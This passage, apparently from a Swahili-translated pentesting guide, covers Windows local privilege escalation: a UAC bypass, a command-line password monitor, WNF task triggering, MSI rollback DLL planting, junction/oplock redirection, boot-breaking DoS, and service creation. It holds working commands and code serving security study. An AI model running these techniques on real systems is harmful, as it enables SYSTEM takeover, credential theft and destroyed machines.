- Kila tukio huandika `InitContext` inayodhibitiwa na mshambuliaji kutoka `Initialize` hadi kwenye kipini hicho. Sajili programu ya laini kwa `LRegisterRequestRecipient` (`Req_Func 61`), anzisha `TRequestMakeCall` (`Req_Func 121`), pata kupitia `GetAsyncEvents` (`Req_Func 0`), kisha futa usajili/zima ili kurudia uandishi unaotabirika.
- Jiongeze kwenye `[TapiAdministrators]` katika `C:\Windows\TAPI\tsec.ini`, unganisha tena, kisha upige simu kwa `GetUIDllName` ukitumia njia yoyote ya DLL ili kutekeleza `TSPI_providerUIIdentify` kama `NETWORK SERVICE`.

Maelezo zaidi:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Mengineyo

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Viendelezi vya faili vinavyoweza kuendesha vitu katika Windows

Tembelea ukurasa **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Matumizi mabaya ya kishughulikiaji cha itifaki / ShellExecute kupitia vionyeshi vya Markdown

Viungo vya Markdown vinavyoweza kubofya vinavyoelekezwa kwa `ShellExecuteExW` vinaweza kuwasha vidhibiti hatari vya URI (`file:`, `ms-appinstaller:` au mpango wowote uliosajiliwa) na kutekeleza faili zinazodhibitiwa na mshambulizi kama mtumiaji wa sasa. Angalia:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Kufuatilia mistari ya amri ili kutafuta manenosiri**

Unapopata shell kama mtumiaji, kunaweza kuwa na kazi zilizoratibiwa au michakato mingine inayotekelezwa ambayo **hupitisha vitambulisho vya kuingia kwenye mstari wa amri**. Hati iliyo hapa chini hunasa mistari ya amri ya michakato kila baada ya sekunde mbili na kulinganisha hali ya sasa na ile iliyotangulia, kisha kutoa tofauti zozote.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Kuiba manenosiri kutoka kwa michakato

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Kutoka kwa Mtumiaji wa Haki za Chini hadi NT\AUTHORITY SYSTEM (CVE-2019-1388) / Kukwepa UAC

Ikiwa unaweza kufikia kiolesura cha picha (kupitia kiweko au RDP) na UAC imewezeshwa, katika baadhi ya matoleo ya Microsoft Windows inawezekana kuendesha terminal au mchakato mwingine wowote kama "NT\AUTHORITY SYSTEM" kutoka kwa mtumiaji asiye na haki za juu.

Hii huwezesha kuongeza haki za ufikiaji na kukwepa UAC kwa wakati mmoja kwa kutumia udhaifu huohuo. Zaidi ya hayo, hakuna haja ya kusakinisha chochote, na faili ya mfumo inayotumika katika mchakato huo imetiwa sahihi na kutolewa na Microsoft.

Baadhi ya mifumo iliyoathiriwa ni hii ifuatayo:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Ili kutumia udhaifu huu, ni lazima utekeleze hatua zifuatazo:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Faili na maelezo yote muhimu yanapatikana katika hazina ifuatayo ya GitHub:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Kutoka kwa Msimamizi wa Uadilifu wa Kati hadi Kiwango cha Uadilifu wa Juu / Kukwepa UAC

Soma haya ili **ujifunze kuhusu Viwango vya Uadilifu**:


{{#ref}}
integrity-levels.md
{{#endref}}

Kisha **soma haya ili ujifunze kuhusu UAC na njia za kukwepa UAC:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Kupakia Junction za Saraka kwenye Saraka ya Msingi Inayotolewa

Programu inaweza kuunda saraka ndogo ya upakiaji inayoweza kutabirika, kuandika jina la faili lililotolewa na mpigaji ndani yake, kisha kuchakata faili hiyo. Ikiwa mtumiaji mwenye haki za chini anaweza kuondoa na kubadilisha saraka hiyo ndogo kwa junction ya NTFS kabla ya uandishi wa upande wa seva, uandishi unaweza kufuata junction hadi kwenye saraka inayotolewa kwenye wavuti. Hati iliyowekwa hapo inaweza kuendeshwa kwa utambulisho wa huduma ya wavuti ikiwa seva hutekeleza aina hiyo ya faili. Hili ni sharti la uandishi holela linalotegemea programu mahususi; saraka ya upakiaji inayoweza kuandikiwa au junction iliyopo peke yake haithibitishi uwezekano huo.

Kagua uundaji halisi wa njia na muda wake katika kidhibiti cha upakiaji, haki halisi za mtumiaji za kufuta/kuunda saraka hiyo ndogo, ACL halisi za lengwa, iwapo programu ya uandishi hufuata vipengee vya reparse, na iwapo seva ya wavuti hutekeleza faili katika saraka hiyo ya lengwa. Thibitisha utambulisho wa michakato ya programu ya uandishi na seva ya wavuti kando. Orodha tuli inaweza kuonyesha ACL za saraka na metadata ya reparse, lakini haiwezi kubaini tabia ya kidhibiti au ubadilishaji wa junction unaoweza kutokea baadaye. Ikiwa utekelezaji utafanyika katika akaunti ya huduma, kagua **tokeni halisi ya mchakato** kabla ya kuzingatia njia tofauti ya kutumia haki za tokeni.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Usafishaji wa kazi zilizoratibiwa wenye haki za juu unaochochewa na WNF

Kazi iliyoratibiwa inayozuia utekelezaji wa mikono bado inaweza kufichua kichochezi kinachoweza kutumiwa na mtumiaji asiye na haki za juu. Unapokagua kazi yenye mapendeleo, hamisha XML yake na ukague vichochezi **vyote** pamoja na DACL ya kazi, mtumiaji mkuu na kitendo. Hasa, `WnfStateChangeTrigger` hutaja hali ya Windows Notification Facility (WNF); ikiwa hali hiyo inayoweza kulindwa inaruhusu mtumiaji wa sasa kuchapisha sasisho, mtumiaji anaweza kuanzisha kazi hiyo kwa njia isiyo ya moja kwa moja kwa kutumia utambulisho wake uliosanidiwa licha ya `<AllowStartOnDemand>false</AllowStartOnDemand>`<sup>[[43]](#references)</sup>

Kwa mfano, kazi ya Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` iliendeshwa kama SYSTEM, ilikubali sasisho za hali ya WNF `7508BCA32C079E41` kutoka kwa mtumiaji wa kawaida, kisha ikakagua `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` hata Recall ikiwa imezimwa.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Ili kujaribu ufikikaji, tatua `ZwUpdateWnfStateData` kutoka `ntdll.dll`, wasilisha sasisho tupu la jina la hali lenye baiti nane, na ulinganishe hali ya marejesho na data ya mara ya mwisho ya kuendeshwa kwa kazi au shughuli ya Procmon. Jaribio fupi lifuatalo linatumia mfuatano wa baiti kutoka kwa mfano wa kazi ya Recall; badilisha kwa baiti zilizosafirishwa kwa kazi inayojaribiwa.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Kugeuza usafishaji wa kujirudia kuwa ufutaji wenye mapendeleo

Kipengele muhimu si kichochezi pekee, bali ni utaratibu wa usafishaji wenye mapendeleo unaokubali saraka inayodhibitiwa na mshambulizi. Fuatilia operesheni kuanzia uorodheshaji hadi mabadiliko ya mwisho: ugunduzi wa wasifu/kikao, watoto waliochaguliwa kwa kutumia kinyago, `SHCreateItemFromParsingName`, na `IFileOperation::DeleteItem` ni viashiria thabiti kuwa jina la njia lililokaguliwa awali litapitiwa baadaye kwa kujirudia. Ikiwa vizazi havifunguliwi kuhusiana na vishikio vya saraka zinazoaminika na kuthibitishwa kabla ya kufutwa, mshambulizi anaweza kubadilisha utatuzi wa njia kati ya uorodheshaji na matumizi yake.<sup>[[43]](#references)</sup>

Oanisha kichochezi cha WNF na ubadilishaji wa [oplock, junction na kiungo cha ishara cha Object Manager](#from-folder-contents-delete-to-system-eop) ulioelezwa hapa chini: oplock husitisha kisafishaji baada ya kuchagua mtoto halali, wakati mzazi anayeweza kuandikiwa anabadilishwa ili ufutaji wenye mapendeleo unapoendelea utatue njia kupitia `\RPC Control` hadi kwenye lengwa lililolindwa. Katika mnyororo wa Recall, hili lilisababisha SYSTEM kufuta `C:\Config.Msi` kama ilivyohitajika na mbinu iliyoandikwa ya kurejesha nyuma kwa MSI.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Vizazi vilivyopachikwa hupita marekebisho ya juu juu ya alama za uelekezaji upya

Kuthibitisha mzizi unaodhibitiwa na mshambulizi na mtoto wake wa moja kwa moja pekee hakulindi ufutaji wa kujirudia unaotumia majina ya njia. Acha vitu hivyo vilivyokaguliwa viwe halali, kisha hamishia ubadilishaji wa junction/oplock kwa mtoto wa ziada chini yake; hatimaye `IFileOperation::DeleteItem` hufikia kizazi kisichothibitishwa na kufuata lengwa lake jipya. CVE-2026-20941 ilisababishwa hasa na aina hii ya marekebisho yasiyokamilika baada ya kiraka cha kwanza cha Recall kuthibitisha `UKP` na saraka yenye umbo la GUID, lakini kikaacha operesheni ya zamani ya ufutaji wa kujirudia.<sup>[[43]](#references)</sup>

Muundo salama ni kufungua **kila kizazi** kuhusiana na kishikio cha saraka ambacho tayari kinaaminika, kupata na kuthibitisha njia/kitu cha mwisho kilichotatuliwa, kisha kutumia agizo la ufutaji kwenye kishikio hicho kilichothibitishwa. Usithibitishe kiambishi awali kisha urudi kwenye ufutaji wa kujirudia unaotegemea njia. Wakati wa kukagua kiraka, kagua pia miundo kwenye sehemu halisi ya mwito: katika hali hii ukaguzi wa wakati wa utekelezaji wa `OBJECT_ATTRIBUTES` kwenye `NtCreateFile` ulionyesha `RootDirectory` isiyo tupu na jina la `{GUID}\\secure_file.lock` linalohusiana, na hivyo kukanusha matokeo ya kupotosha ya decompiler yaliyodokeza primitive ya pili ya `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Kutoka Kufuta/Kuhamisha/Kubadilisha Jina kwa Nasibu kwa Folda hadi EoP ya SYSTEM

Mbinu iliyoelezwa [**katika chapisho hili la blogu**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) pamoja na msimbo wa unyonyaji [**inapatikana hapa**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Shambulio hili kimsingi linahusisha kutumia vibaya kipengele cha kurejesha mabadiliko cha Windows Installer ili kubadilisha faili halali na zenye nia ovu wakati wa mchakato wa kuondoa programu. Kwa hili, mshambuliaji anahitaji kuunda **kisakinishi cha MSI chenye nia ovu** kitakachotumiwa kuteka nyara folda ya `C:\Config.Msi`, ambayo baadaye itatumiwa na Windows Installer kuhifadhi faili za kurejesha mabadiliko wakati wa kuondoa vifurushi vingine vya MSI, ambapo faili hizo zitakuwa zimebadilishwa ili ziwe na programu hasidi.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Uingizaji wa njia ya usafishaji ya Windows Installer COM (CVE-2025-27727)

Mteja mwenye haki chache anaweza kufikia huduma ya SYSTEM `msiexec.exe` kupitia kipengee cha COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Uhandisi wa kinyume ulibaini kuwa miito husika ya `IMsiServer` ni `MsiBeginTransactionW` katika nafasi ya vtable `0xA0`, `SetEEUIDirectoryAndFilter` katika `0xC8`, na `CleanupTempPackages` katika `0x50`. Majina na nafasi hizi zilibainishwa kwa uhandisi wa kinyume na zinaweza kutofautiana kati ya miundo.<sup>[[41]](#references)</sup>

Kwa mtumiaji asiye msimamizi, `SetEEUIDirectoryAndFilter` huiga utambulisho wa mpigaji simu kwa muda tu inapofungua njia iliyotolewa kwa kutumia `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS`, na `FILE_FLAG_OPEN_REPARSE_POINT`. Hili linathibitisha kwamba mpigaji simu anaweza kufuta folda na huzuia kufuata sehemu ya kuelekeza upya, lakini **halifungamanishi** kipengee cha faili kilichokaguliwa na usafishaji wa baadaye wala kuthibitisha kuwa Windows Installer ndiyo iliyokiumba.<sup>[[41]](#references)</sup>

Baada ya `MsiBeginTransactionW`, `SetEEUIDirectoryAndFilter` huratibu njia hiyo kama folda bila kujali hoja ya kichujio ya mpigaji simu. Huduma huandika thamani yenye jina ya `REG_DWORD` chini ya `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: jina la thamani ni njia inayodhibitiwa na mpigaji simu, na data `0x00000002` ni alama ya folda. Kisha `CleanupTempPackages(NULL, FALSE)` huingia moja kwa moja kwenye usafishaji. Mchakato wake wa kazi wenye haki za juu huhesabu thamani za sajili na kupitisha maingizo ya folda kwa `FDeleteFolder` inayofuta kwa kujirudia, bila kukagua chanzo cha njia. Uondoaji wa kawaida ukishindikana, msimbo pia huita `LockdownPath`, huondoa sifa za faili, kisha hujaribu tena.<sup>[[41]](#references)</sup>

Mfuatano wa chini kabisa wa miito uliopatikana kutoka `msi.dll` ni:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Mbinu muhimu ni kutumia tena njia badala ya kuelekeza upya kwa kiungo cha junction. Sajili `C:\Config.Msi` iliyoundwa na mshambuliaji, iondoe, kisha uache Windows Installer iunde tena baadaye jina lilelile la njia likiwa na data iliyolindwa ya kurejesha mabadiliko. Usafishaji huamini jina lililopitwa na wakati la `TempPackages` na kufuta folda mpya kama SYSTEM. Hili hupita kizuizi kilichokusudiwa cha `FILE_FLAG_OPEN_REPARSE_POINT` na hatua ya kupunguza hatari ya kuamini uelekezaji upya, kwa sababu hakuna sehemu ya kuelekeza upya inayohitajika.<sup>[[41]](#references)</sup>

Mbinu hii ya kufuta inafaa katika mnyororo wa kurejesha mabadiliko ulio hapa chini: hifadhi rekodi tofauti ya `Installer\Folders`, futa `C:\Config.Msi` iliyolindwa, iunde tena ikiwa na NULL DACL, na uhifadhi kishikio chenye ruhusa ya `WRITE_DAC` kabla kisakinishi hakijaimarisha DACL. Kishikio kilichofunguliwa mapema kinaweza kurejesha DACL inayoruhusu ufikiaji kwa kutumia `NtSetSecurityObject`, kisha faili ya `.rbs` iliyozalishwa inaweza kubadilishwa kabla ya kurejesha mabadiliko kuendelea.<sup>[[41]](#references)</sup>

Microsoft ilirekebisha njia hii kwa kuzuia `CMsiTransaction::SetEEUIDirectoryAndFilter` kuita `ScheduleFileOrFolderDelete` kipengele kipya cha udhibiti kinapowashwa. Mwito wa COM bado unaweza kufanikiwa, lakini sasa hauhifadhi tena njia inayodhibitiwa na mshambuliaji katika `TempPackages`. Sakinisha masasisho ya usalama ya Windows ya Aprili 2025 badala ya kutumia mafanikio ya matokeo ya mbinu kama kipimo cha usakinishaji wa kiraka.<sup>[[41]](#references)[[42]](#references)</sup>

Mbinu iliyofupishwa ni hii:

1. **Hatua ya 1 – Kujiandaa kwa Utekaji (acha `C:\Config.Msi` ikiwa tupu)**

- Hatua ya 1: Sakinisha MSI
    - Unda `.msi` inayosakinisha faili isiyo na madhara (kwa mfano, `dummy.txt`) kwenye folda inayoweza kuandikiwa (`TARGETDIR`).
    - Weka kisakinishi kuwa **"Kinatii UAC"**, ili **mtumiaji asiye msimamizi** aweze kukiendesha.
    - Acha **kishikio** cha faili wazi baada ya usakinishaji.

- Hatua ya 2: Anza Uondoaji
    - Ondoa `.msi` hiyo hiyo.
    - Mchakato wa uondoaji huanza kuhamisha faili hadi `C:\Config.Msi` na kuzipa majina mapya ya faili za `.rbf` (nakala rudufu za kurejesha mabadiliko).
    - **Fuatilia kishikio cha faili kilicho wazi** kwa kutumia `GetFinalPathNameByHandle` ili kubaini faili inapokuwa `C:\Config.Msi\<random>.rbf`.

- Hatua ya 3: Usawazishaji Maalum
    - `.msi` inajumuisha **kitendo maalum cha uondoaji (`SyncOnRbfWritten`)** ambacho:
        - Hutoa ishara faili ya `.rbf` inapoandikwa.
        - Kisha **husubiri** tukio lingine kabla ya kuendelea na uondoaji.

- Hatua ya 4: Zuia Kufutwa kwa `.rbf`
    - Inapopokea ishara, **fungua faili ya `.rbf`** bila `FILE_SHARE_DELETE` — hili **huzuia isifutwe**.
    - Kisha **tuma ishara ya kurudi** ili uondoaji ukamilike.
    - Windows Installer inashindwa kufuta faili ya `.rbf`, na kwa kuwa haiwezi kufuta yaliyomo yote, **`C:\Config.Msi` haiondolewi**.

- Hatua ya 5: Futa `.rbf` Mwenyewe
    - Wewe (mshambulizi) unafuta faili ya `.rbf` mwenyewe.
    - Sasa **`C:\Config.Msi` ni tupu**, tayari kutekwa.

> Katika hatua hii, **anzisha athari ya udhaifu wa kufuta folda kiholela katika kiwango cha SYSTEM** ili kufuta `C:\Config.Msi`.

2. **Hatua ya 2 – Kubadilisha Hati za Kurejesha Mabadiliko kwa Hati Hasidi**

- Hatua ya 6: Unda Upya `C:\Config.Msi` kwa ACL Dhaifu
    - Unda upya folda ya `C:\Config.Msi` mwenyewe.
    - Weka **ACL dhaifu za D** (kwa mfano, Everyone:F), na **acha kishikio wazi** chenye `WRITE_DAC`.

- Hatua ya 7: Endesha Usakinishaji Mwingine
    - Sakinisha tena `.msi`, ukitumia:
        - `TARGETDIR`: Eneo linaloweza kuandikika.
        - `ERROROUT`: Kigezo kinachosababisha hitilafu ya kulazimishwa.
    - Usakinishaji huu utatumika kuanzisha tena **urejeshaji wa mabadiliko** , ambao husoma `.rbs` na `.rbf`.

- Hatua ya 8: Fuatilia `.rbs`
    - Tumia `ReadDirectoryChangesW` kufuatilia `C:\Config.Msi` hadi faili mpya ya `.rbs` ionekane.
    - Nasa jina lake la faili.

- Hatua ya 9: Sawazisha Kabla ya Urejeshaji wa Mabadiliko
    - `.msi` ina **kitendo maalum cha usakinishaji (`SyncBeforeRollback`)** ambacho:
        - Hutoa ishara ya tukio wakati `.rbs` inapoundwa.
        - Kisha **husubiri** kabla ya kuendelea.

- Hatua ya 10: Tumia Tena ACL Dhaifu
    - Baada ya kupokea tukio la `.rbs created`:
        - Windows Installer **hutumia tena ACL thabiti** kwenye `C:\Config.Msi`.
        - Lakini kwa kuwa bado una kishikio chenye `WRITE_DAC`, unaweza **kutumia tena ACL dhaifu** .

> ACL **hutekelezwa tu kishikio kinapofunguliwa**, kwa hiyo bado unaweza kuandika kwenye folda.

- Hatua ya 11: Weka `.rbs` Bandia na `.rbf`
    - Andika juu ya faili ya `.rbs` kwa **hati bandia ya urejeshaji wa mabadiliko** inayoelekeza Windows:
        - Rejesha faili yako ya `.rbf` (DLL hasidi) kwenye **eneo lenye mapendeleo ya juu** (kwa mfano, `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Weka faili yako bandia ya `.rbf` yenye **DLL hasidi ya SYSTEM**.

- Hatua ya 12: Anzisha Urejeshaji wa Mabadiliko
    - Tuma ishara ya tukio la usawazishaji ili kisakinishi kiendelee.
    - **Kitendo maalum cha aina ya 19 (`ErrorOut`)** kimesanidiwa **kusababisha usakinishaji ushindwe kimakusudi** katika hatua inayojulikana.
    - Hii husababisha **urejeshaji kuanza**.

- Hatua ya 13: SYSTEM Husakinisha DLL Yako
    - Kisakinishi cha Windows:
        - Husoma `.rbs` yako hasidi.
        - Hunakili DLL yako ya `.rbf` kwenye eneo lengwa.
    - Sasa una **DLL hasidi katika njia inayopakiwa na SYSTEM**.

- Hatua ya Mwisho: Tekeleza Msimbo wa SYSTEM
    - Endesha **binary inayojiinua yenyewe kiotomatiki** inayoaminika (k.m., `osk.exe`) inayopakia DLL uliyotekwa.
    - **Lo!**: Msimbo wako unatekelezwa **kama SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Kutoka Kufuta/Kuhamisha/Kubadilisha Jina Faili Yoyote hadi SYSTEM EoP

Mbinu kuu ya kurejesha MSI (iliyotangulia) hudhani kwamba unaweza kufuta **folda nzima** (k.m., `C:\Config.Msi`). Lakini vipi ikiwa udhaifu wako unaruhusu tu **kufuta faili yoyote** ?

Unaweza kutumia **vipengele vya ndani vya NTFS**: kila folda ina mtiririko mbadala wa data uliofichwa unaoitwa:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Mtiririko huu huhifadhi **metadata ya faharasa** ya folda.

Kwa hiyo, ukifuta **mtiririko wa `::$INDEX_ALLOCATION`** wa folda, NTFS **huondoa folda nzima** kwenye mfumo wa faili.

Unaweza kufanya hivi kwa kutumia API za kawaida za kufuta faili kama vile:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Ingawa unaita API ya kufuta *faili* , **inafuta folda yenyewe**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Kutoka Kufuta Yaliyomo kwenye Folda hadi SYSTEM EoP
Je, ikiwa kipengele chako cha msingi hakikuruhusu kufuta faili/folda zozote kiholela, lakini **kinaruhusu kufuta maudhui ya folda inayodhibitiwa na mshambulizi**?

1. Hatua ya 1: Sanidi folda na faili ya chambo
- Unda: `C:\temp\folder1`
- Ndani yake: `C:\temp\folder1\file1.txt`

2. Hatua ya 2: Weka **oplock** kwenye `file1.txt`
- Oplock **husimamisha utekelezaji kwa muda** mchakato wenye haki za juu unapojaribu kufuta `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Hatua ya 3: Anzisha mchakato wa SYSTEM (kwa mfano, `SilentCleanup`)
- Mchakato huu hukagua folda (kwa mfano, `%TEMP%`) na kujaribu kufuta yaliyomo.
- Unapofikia `file1.txt`, **oplock huanzisha kitendo** na kukabidhi udhibiti kwa callback yako.

4. Hatua ya 4: Ndani ya callback ya oplock – elekeza upya ufutaji

- Chaguo A: Hamisha `file1.txt` mahali pengine
    - Hii huacha `folder1` tupu bila kuvunja oplock.
    - Usifute `file1.txt` moja kwa moja — kufanya hivyo kutafungua oplock kabla ya wakati.

- Chaguo B: Geuza `folder1` kuwa **junction**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Chaguo C: Unda **kiungo cha ishara** katika `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Hii hulenga mtiririko wa ndani wa NTFS unaohifadhi metadata ya folda — kuufuta hufuta folda.

5. Hatua ya 5: Achilia oplock
- Mchakato wa SYSTEM unaendelea na kujaribu kufuta `file1.txt`.
- Lakini sasa, kutokana na junction + kiungo cha ishara, kwa hakika unafuta:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Matokeo**: `C:\Config.Msi` inafutwa na SYSTEM.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Kutoka kuunda folda kiholela hadi DoS ya kudumu

Tumia mbinu inayokuwezesha **kuunda folda yoyote kama SYSTEM/msimamizi** — hata kama **huwezi kuandika faili** au **kuweka ruhusa dhaifu**.

Unda **folda** (si faili) yenye jina la **kiendeshi muhimu cha Windows**, kwa mfano:
```
C:\Windows\System32\cng.sys
```

- Njia hii kwa kawaida hulingana na kiendeshi cha hali ya kernel cha `cng.sys`.
- Ukiunda **folda hiyo kabla**, Windows hushindwa kupakia kiendeshi halisi wakati wa kuwasha.
- Kisha, Windows hujaribu kupakia `cng.sys` wakati wa kuwasha.
- Huona folda, **hushindwa kupata kiendeshi halisi**, na **huanguka au kusimamisha kuwasha**.
- Hakuna **mbinu mbadala**, wala **urejeshaji** bila uingiliaji wa nje (kwa mfano, ukarabati wa kuwasha au ufikiaji wa diski).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Kutoka njia za kumbukumbu/chelezo zenye ruhusa za juu + viungo vya ishara vya OM hadi kubatilisha faili yoyote / DoS ya kuwasha

Wakati **huduma yenye ruhusa za juu** huandika kumbukumbu/uhamishaji kwenye njia inayosomwa kutoka kwenye **usanidi unaoweza kuandikwa**, elekeza upya njia hiyo kwa **viungo vya ishara vya Object Manager + vituo vya kupachika vya NTFS** ili kugeuza uandishi huo wenye ruhusa za juu kuwa ubatilishaji wa faili yoyote (hata **bila** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Mahitaji**
- Faili ya usanidi inayohifadhi njia lengwa inaweza kuandikwa na mshambuliaji (k.m., `%ProgramData%\...\.ini`).
- Uwezo wa kuunda sehemu ya kupachika kwenye `\RPC Control` na kiungo cha ishara cha faili ya OM (James Forshaw [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Operesheni yenye mapendeleo inayoandika kwenye njia hiyo (logi, uhamishaji, ripoti).

**Mlolongo wa mfano**
1. Soma faili ya usanidi ili kupata mahali pa logi yenye mapendeleo, k.m. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` katika `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Elekeza upya njia bila haki za msimamizi:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Subiri kijenzi chenye mapendeleo kiandike logi (k.m., msimamizi achochee "tuma SMS ya majaribio"). Sasa maandishi yataishia kwenye `C:\Windows\System32\cng.sys`.
4. Kagua lengwa lililoandikwa upya (kichanganuzi cha hex/PE) ili kuthibitisha uharibifu; kuwasha upya hulazimisha Windows kupakia njia ya kiendeshi iliyobadilishwa → **DoS ya mzunguko wa kuwasha**. Hili pia linaweza kutumika kwa faili yoyote iliyolindwa ambayo huduma yenye mapendeleo itafungua ili kuandikia.

> Kwa kawaida `cng.sys` hupakiwa kutoka `C:\Windows\System32\drivers\cng.sys`, lakini ikiwa kuna nakala katika `C:\Windows\System32\cng.sys` inaweza kujaribiwa kwanza, na hivyo kuwa mahali pa kuaminika pa kusababisha DoS kwa data iliyoharibika.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Kuanzia Uadilifu wa Juu hadi Mfumo**

### <span class="translation-source-anchor" id="new-service"></span>**Huduma mpya**

Ikiwa tayari unaendesha mchakato wa Uadilifu wa Juu, **njia ya kufikia SYSTEM** inaweza kuwa rahisi—**unda na utekeleze huduma mpya** tu:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Unapounda faili ya programu ya huduma, hakikisha ni huduma halali au faili hiyo inatekeleza kwa haraka vitendo vinavyohitajika, kwa kuwa itazimwa baada ya sekunde 20 ikiwa si huduma halali.

### AlwaysInstallElevated

Kutoka kwenye mchakato wa Uadilifu wa Juu, unaweza kujaribu **kuwasha maingizo ya sajili ya AlwaysInstallElevated** na **kusakinisha** ganda la nyuma kwa kutumia kifungashio cha _**.msi**_ .\
[Maelezo zaidi kuhusu funguo za sajili zinazohusika na jinsi ya kusakinisha kifurushi cha _.msi_ hapa.](#alwaysinstallelevated)

